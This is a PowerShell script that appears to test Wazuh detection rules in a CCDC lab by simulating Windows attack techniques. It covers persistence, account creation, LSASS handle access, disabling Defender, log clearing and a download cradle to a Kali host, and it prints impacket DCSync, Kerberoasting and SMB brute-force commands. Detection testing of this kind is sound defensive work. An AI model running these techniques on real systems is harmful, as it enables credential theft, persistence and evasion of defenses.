#Requires -RunAsAdministrator
param(
    [string]$KaliIp = ''
)

$ErrorActionPreference = 'Continue'
Import-Module (Join-Path $PSScriptRoot 'lib\Common.psm1') -Force

if (-not $KaliIp) {
    $KaliIp = Read-Host 'Enter Kali IP (optional, press Enter to skip network/brute-force prompt)'
}

$WinIp = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.InterfaceAlias -notmatch 'Loopback' -and $_.IPAddress -notmatch '^169\.254\.' } | Select-Object -First 1 -ExpandProperty IPAddress)

Write-Step '0. Ensuring Windows Audit Policies & PS ScriptBlock Logging'
auditpol /set /subcategory:"Logon" /success:enable /failure:enable | Out-Null
auditpol /set /subcategory:"Credential Validation" /success:enable /failure:enable | Out-Null
auditpol /set /subcategory:"Other Object Access Events" /success:enable /failure:enable | Out-Null
auditpol /set /subcategory:"Audit Policy Change" /success:enable /failure:enable | Out-Null
auditpol /set /subcategory:"Filtering Platform Policy Change" /success:enable /failure:enable | Out-Null
$sbPath = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging'
New-Item -Path $sbPath -Force | Out-Null
Set-ItemProperty -Path $sbPath -Name 'EnableScriptBlockLogging' -Value 1 -Type DWord -Force
Write-Ok 'Audit policies and ScriptBlock logging enabled.'

Write-Step '1. Host & AD Discovery (101028)'
cmd.exe /c 'whoami >nul & net user >nul & net localgroup administrators >nul'
nltest.exe /dclist: 2>$null | Out-Null
Write-Ok 'Discovery commands executed.'

Write-Step '2. Archive Staging (101030)'
$lootSrc = Join-Path $env:TEMP 'ccdc_loot_src.txt'
$lootZip = Join-Path $env:TEMP 'ccdc_loot.zip'
Set-Content -Path $lootSrc -Value 'ccdc test'
powershell.exe -NoProfile -Command "Compress-Archive -Path '$lootSrc' -DestinationPath '$lootZip' -Force"
Remove-Item -Path $lootSrc, $lootZip -Force -ErrorAction SilentlyContinue
Write-Ok 'Archive staging test completed.'

Write-Step '3. User/Temp & Public Path Execution (101017)'
$tempExe = Join-Path $env:LOCALAPPDATA 'Temp\ccdc_temp_exec.exe'
$pubExe  = 'C:\Users\Public\ccdc_pub_exec.exe'
Copy-Item -Path 'C:\Windows\System32\where.exe' -Destination $tempExe -Force
Copy-Item -Path 'C:\Windows\System32\where.exe' -Destination $pubExe -Force
& $tempExe cmd.exe | Out-Null
& $pubExe cmd.exe | Out-Null
Remove-Item -Path $tempExe, $pubExe -Force -ErrorAction SilentlyContinue
Write-Ok 'Temp and Public path executions completed.'

Write-Step '4. Sacrificial Process (101024)'
cmd.exe /c 'rundll32.exe'
powershell.exe -NoProfile -Command "Start-Process -FilePath 'dllhost.exe' -ArgumentList '/?' -WindowStyle Hidden -Wait" 2>$null
Write-Ok 'Sacrificial process tests completed.'

Write-Step '5. Suspicious PowerShell ScriptBlock & AMSI Pattern (101003, 101032)'
powershell.exe -NoProfile -Command "`$null = 'DownloadString'; `$null = 'IEX'; `$null = 'AmsiUtils'"
Write-Ok 'PowerShell ScriptBlock tests completed.'

Write-Step '6. Download Cradle & Outbound Connection (101016, 101015)'
$targetUrl = if ($KaliIp) { "http://${KaliIp}:4444/ccdc_test" } else { 'https://raw.githubusercontent.com/ejrad/shortandmemorablerepositoryname/main/README.md' }
powershell.exe -NoProfile -Command "try { Invoke-WebRequest -Uri '$targetUrl' -TimeoutSec 3 -UseBasicParsing | Out-Null } catch {}"
cmd.exe /c 'curl.exe -s -m 2 http://127.0.0.1:9/ccdc_curl >nul 2>&1'
Write-Ok 'Download cradle / outbound tests completed.'

Write-Step '7. Registry Run Key Persistence (101019)'
$runKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
New-ItemProperty -Path $runKey -Name 'ccdc_test_run' -Value 'C:\Windows\System32\cmd.exe /c exit' -PropertyType String -Force | Out-Null
Remove-ItemProperty -Path $runKey -Name 'ccdc_test_run' -Force -ErrorAction SilentlyContinue
$hklmRun = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'
New-ItemProperty -Path $hklmRun -Name 'ccdc_test_hklm' -Value 'C:\Windows\System32\cmd.exe /c exit' -PropertyType String -Force | Out-Null
Remove-ItemProperty -Path $hklmRun -Name 'ccdc_test_hklm' -Force -ErrorAction SilentlyContinue
Write-Ok 'Registry persistence tests completed and cleaned up.'

Write-Step '8. Scheduled Task Persistence (101002)'
schtasks.exe /Create /TN 'CCDC_Test_Task' /TR 'cmd.exe /c exit' /SC ONCE /ST 23:59 /F | Out-Null
schtasks.exe /Delete /TN 'CCDC_Test_Task' /F | Out-Null
Write-Ok 'Scheduled task test completed and cleaned up.'

Write-Step '9. Account Creation, Group Add & Deletion (101001)'
net.exe user ccdc_testred 'P@ssw0rd123!' /add | Out-Null
net.exe localgroup Administrators ccdc_testred /add 2>$null | Out-Null
net.exe localgroup Administrators ccdc_testred /delete 2>$null | Out-Null
net.exe user ccdc_testred /delete | Out-Null
Write-Ok 'Account manipulation test completed and cleaned up.'

Write-Step '10. File Timestomping (101023)'
$tsFile = Join-Path $env:TEMP 'ccdc_ts_test.txt'
Set-Content -Path $tsFile -Value 'timestomp test'
(Get-Item $tsFile).CreationTime = Get-Date '2020-01-01 00:00:00'
Remove-Item -Path $tsFile -Force -ErrorAction SilentlyContinue
Write-Ok 'Timestomp test completed.'

Write-Step '11. LOLBin / MiniDump / Lateral Movement / Impact Dry-Run (101006, 101008, 101025, 101029, 101031)'
try { Start-Process -FilePath 'cmd.exe' -ArgumentList '/c certutil.exe -urlcache -f http://127.0.0.1:9/ccdc_lolbin NUL >nul 2>&1' -WindowStyle Hidden -Wait -ErrorAction Stop } catch { Write-Warn 'Defender blocked certutil dry-run (expected; triggers 101006/62123).' }
cmd.exe /c 'echo sc create ccdc_svc binPath= C:\Windows\Temp\x.exe >nul'
cmd.exe /c 'echo rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 0 ccdc.dmp full >nul'
cmd.exe /c 'echo wmic /node:127.0.0.1 process call create cmd >nul'
cmd.exe /c 'echo vssadmin delete shadows /all /quiet >nul'
cmd.exe /c 'echo Set-NetFirewallProfile -Enabled False >nul'
Write-Ok 'LOLBin, MiniDump, lateral movement, and impact dry-runs completed.'

Write-Step '12. Firewall Rule Tamper & Public/ProgramData Drop (101037, 101039)'
netsh.exe advfirewall firewall add rule name="CCDC_Test_FW" dir=in action=allow protocol=TCP localport=65432 | Out-Null
netsh.exe advfirewall firewall delete rule name="CCDC_Test_FW" | Out-Null
$pubFile = 'C:\Users\Public\ccdc_test.ps1'
$pdFile  = 'C:\ProgramData\ccdc_test.bat'
Set-Content -Path $pubFile -Value 'Write-Output ccdc'
Set-Content -Path $pdFile -Value '@echo off'
Start-Sleep -Seconds 2
Remove-Item -Path $pubFile, $pdFile -Force -ErrorAction SilentlyContinue
Write-Ok 'Firewall tamper and Public/ProgramData drop tests completed and cleaned up.'

Write-Step '13. Unmanaged .NET CLR Load (101018)'
$regAsm = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe'
if (Test-Path $regAsm) { & $regAsm 2>$null | Out-Null }
Write-Ok 'Unmanaged .NET CLR load test completed.'

Write-Step '14. WMI Event Subscription Persistence (101020)'
try {
    $filter = New-CimInstance -Namespace root\subscription -ClassName __EventFilter -Property @{
        Name           = 'CCDC_Test_WMI_Filter'
        EventNamespace = 'root\cimv2'
        QueryLanguage  = 'WQL'
        Query          = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
    } -ErrorAction Stop
    Remove-CimInstance -InputObject $filter -ErrorAction SilentlyContinue
} catch {}
Write-Ok 'WMI persistence test completed and cleaned up.'

Write-Step '15. Suspicious Named Pipe (101021)'
try {
    $pipe = New-Object System.IO.Pipes.NamedPipeServerStream('paexec_ccdc_test', [System.IO.Pipes.PipeDirection]::InOut, 1)
    $pipe.Dispose()
} catch {}
Write-Ok 'Suspicious named pipe test completed.'

Write-Step '16. WMI Child Process Execution (101041)'
wmic.exe process call create 'cmd.exe /c exit' 2>$null | Out-Null
Write-Ok 'WMI child process execution test completed.'

Write-Step '17. Suspicious DNS Query (101042)'
Resolve-DnsName -Name 'raw.githubusercontent.com' -Type A -ErrorAction SilentlyContinue | Out-Null
Write-Ok 'Suspicious DNS query test completed.'

Write-Step '18. Explicit Credential Logon 4648 (101043)'
cmd.exe /c 'net use \\127.0.0.1\IPC$ /user:ccdc_fake WrongPass123! >nul 2>&1'
cmd.exe /c 'net use \\127.0.0.1\IPC$ /delete >nul 2>&1'
Write-Ok 'Explicit credential logon test completed.'

foreach ($webDir in @('C:\inetpub\wwwroot', 'C:\xampp\htdocs')) {
    if (Test-Path $webDir) {
        Write-Step "19. Webroot FIM ($webDir) (101012)"
        $webTest = Join-Path $webDir 'ccdc_test.txt'
        Set-Content -Path $webTest -Value 'fim test'
        Start-Sleep -Seconds 2
        Remove-Item -Path $webTest -Force -ErrorAction SilentlyContinue
        Write-Ok "Webroot FIM test ($webDir) completed."
    }
}

if ($KaliIp) {
    $ans = Read-Host "Test SMB brute force (101004, 101005)? Temporarily enables File and Printer Sharing (Enter=yes / 'skip')"
    if ($ans.ToLower() -ne 'skip') {
        $wasEnabled = (Get-NetFirewallRule -DisplayGroup 'File and Printer Sharing' -ErrorAction SilentlyContinue | Where-Object { $_.Enabled -eq 'True' }).Count -gt 0
        Enable-NetFirewallRule -DisplayGroup 'File and Printer Sharing' -ErrorAction SilentlyContinue
        Write-Host "`n[KALI ACTION] Run 6 SMB login attempts from Kali against ${WinIp} (101004, 101005):" -ForegroundColor Yellow
        Write-Host "  nxc smb ${WinIp} -u fakeuser -p <(head -n 6 /usr/share/wordlists/fasttrack.txt)"
        Read-Host 'Press Enter once done on Kali' | Out-Null
        if (-not $wasEnabled) {
            Disable-NetFirewallRule -DisplayGroup 'File and Printer Sharing' -ErrorAction SilentlyContinue
            Write-Ok 'Reverted File and Printer Sharing firewall rules.'
        }
    }

    $ansRdp = Read-Host "Test RDP logon & session change (101009, 101010)? (Enter=yes / 'skip')"
    if ($ansRdp.ToLower() -ne 'skip') {
        Write-Host "`n[KALI ACTION] Connect via RDP from Kali, then disconnect/logoff (101009, 101010):" -ForegroundColor Yellow
        Write-Host "  xfreerdp /v:${WinIp} /u:<USER> /p:<PASS> /cert:ignore"
        Read-Host 'Press Enter once done on Kali' | Out-Null
    }
}

Write-Step '20. Interactive / Manual Edge-Case Tests (101007, 101011, 101014, 101022, 101026-101027, 101033-101036, 101038, 101040)'

$ansDef = Read-Host "Test Defender Real-Time Protection tamper (101007)? Briefly disables & re-enables RTP (Enter=yes / 'skip')"
if ($ansDef.ToLower() -ne 'skip') {
    try {
        Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction Stop
        Start-Sleep -Seconds 2
        Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction Stop
        Write-Ok 'Defender RTP toggled and re-enabled.'
    } catch {
        Write-Warn 'Tamper Protection blocked PowerShell. Manually toggle Real-Time Protection OFF then ON in Windows Security.'
        Read-Host 'Press Enter once re-enabled' | Out-Null
    }
}

$ansLsass = Read-Host "Test direct LSASS OpenProcess handle (101014)? Safe read-handle open/close (Enter=yes / 'skip')"
if ($ansLsass.ToLower() -ne 'skip') {
    try {
        Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public class LsassTest {
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);
}
'@ -ErrorAction SilentlyContinue
        $lsass = Get-Process -Name lsass -ErrorAction Stop
        $h = [LsassTest]::OpenProcess(0x0410, $false, $lsass.Id)
        if ($h -ne [IntPtr]::Zero) { [LsassTest]::CloseHandle($h) | Out-Null }
        Write-Ok 'LSASS OpenProcess test completed.'
    } catch {
        Write-Warn "LSASS access blocked by PPL/Defender: $_"
    }
}

$ansWinrm = Read-Host "Test WinRM remote exec (101034)? Runs localhost WinRM command (Enter=yes / 'skip')"
if ($ansWinrm.ToLower() -ne 'skip') {
    try {
        Invoke-Command -ComputerName localhost -ScriptBlock { cmd.exe /c exit } -ErrorAction Stop
        Write-Ok 'WinRM localhost exec completed.'
    } catch {
        Write-Warn 'WinRM not enabled. From Kali, run:  evil-winrm -i <WIN_IP> -u <USER> -p <PASS>  and execute whoami.'
        Read-Host 'Press Enter once done (or to continue)' | Out-Null
    }
}

$ansLog = Read-Host "Test System event log clear (101011)? WARNING: clears System log! (type 'yes' to run / Enter to skip)"
if ($ansLog.ToLower() -eq 'yes') {
    wevtutil.exe cl System
    Write-Ok 'System log cleared (101011).'
}

$isDc = ((Get-CimInstance Win32_ComputerSystem).DomainRole -ge 4)
if ($isDc) {
    $ansAd = Read-Host "Domain Controller detected! Run Kali AD tests (101026, 101027, 101036, 101038)? (Enter=yes / 'skip')"
    if ($ansAd.ToLower() -ne 'skip') {
        Write-Host "`n[KALI ACTION] Run AD attack tests against DC ${WinIp}:" -ForegroundColor Yellow
        Write-Host "  impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip ${WinIp} -request    # 101026 Kerberoasting"
        Write-Host "  impacket-GetNPUsers <DOMAIN>/ -dc-ip ${WinIp} -usersfile users.txt     # 101036 AS-REP Roasting"
        Write-Host "  impacket-secretsdump <DOMAIN>/<ADMIN>:<PASS>@${WinIp}                  # 101027 DCSync"
        Read-Host 'Press Enter once done on Kali' | Out-Null
    }
} else {
    Write-Warn 'Not a Domain Controller: skipping AD-only rules (101026, 101027, 101036, 101038).'
}

$ansLab = Read-Host "Run manual lab-only prompts (101022 hollowing, 101033 MSSQL, 101035 Sticky Keys, 101040 unsigned driver)? (type 'yes' / Enter to skip)"
if ($ansLab.ToLower() -eq 'yes') {
    Write-Host "`n[MANUAL LAB ACTIONS] Complete any applicable tests, then press Enter:" -ForegroundColor Yellow
    Write-Host '  - 101022: Run a process-hollowing test binary in your lab VM'
    Write-Host '  - 101033: In MSSQL, run:  EXEC xp_cmdshell ''whoami'';'
    Write-Host '  - 101035: Trigger Sticky Keys / Utilman backdoor at lock screen (Shift x5)'
    Write-Host '  - 101040: Load an unsigned test driver (bcdedit /set testsigning on)'
    Read-Host 'Press Enter once done' | Out-Null
}

Write-Ok 'All Windows detection tests finished. Check CCDC Live Triage Dashboard in Wazuh.'
